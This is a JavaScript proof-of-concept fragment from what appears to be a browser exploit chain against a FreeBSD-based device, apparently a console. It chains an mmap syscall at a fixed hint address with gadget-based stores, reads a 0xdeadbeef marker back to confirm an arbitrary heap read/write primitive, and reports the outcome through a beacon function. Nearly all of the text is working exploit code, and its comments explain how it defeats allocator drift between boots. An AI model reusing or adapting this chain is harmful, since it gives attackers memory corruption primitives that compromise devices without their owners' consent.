function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Frame 9: GPU mapping at a CHOSEN address. The allocator drifts per boot
// (0x200bf0000 -> 0x200b84000 across the reboot), so a hardcoded store
// missed and the chain stalled. FreeBSD mmap honors a non-zero hint as
// placement preference: map at 0x30000000 every boot, then store a marker
// into THIS frame's own mapping (known at plan-build time because we asked
// for it). Read-back via the CSS engine decides: stored=0xdeadbeef means
// the full Lua-era heap R/W primitive transferred to the browser lane.
function poc_run() {
  const MARK = 0xdeadbeef;
  const HINT = 0x30000000;

  const plan = [];
  plan.push(poc_syscall(0x1dd, [HINT, 0x200000, 0x33, 0x1002, 0xffffffff, 0]));
  plan.push({ rax: MARK, address: native_context.targets.store_rax, args: [HINT + 0x100] });
  plan.push(poc_call(native_context.targets.errno_fn, []));

  setTimeout(() => {
    try {
      const slot = (k) => BigInt(stage_view.getUint32(RESULT_OFF + k * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + k * 8, true));
      const this_map = slot(1);
      let stored = '';
      try {
        stored = '0x' + read32(HINT + 0x100).toString(16);
      } catch (e) {
        stored = 'THROW';
      }
      let head = '';
      try {
        head = '0x' + read32(HINT + 0x40).toString(16);
      } catch (e) {
        head = 'THROW';
      }
      beacon('RW2', 'map=0x' + this_map.toString(16) +
        '|stored=' + stored + '|head=' + head);
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
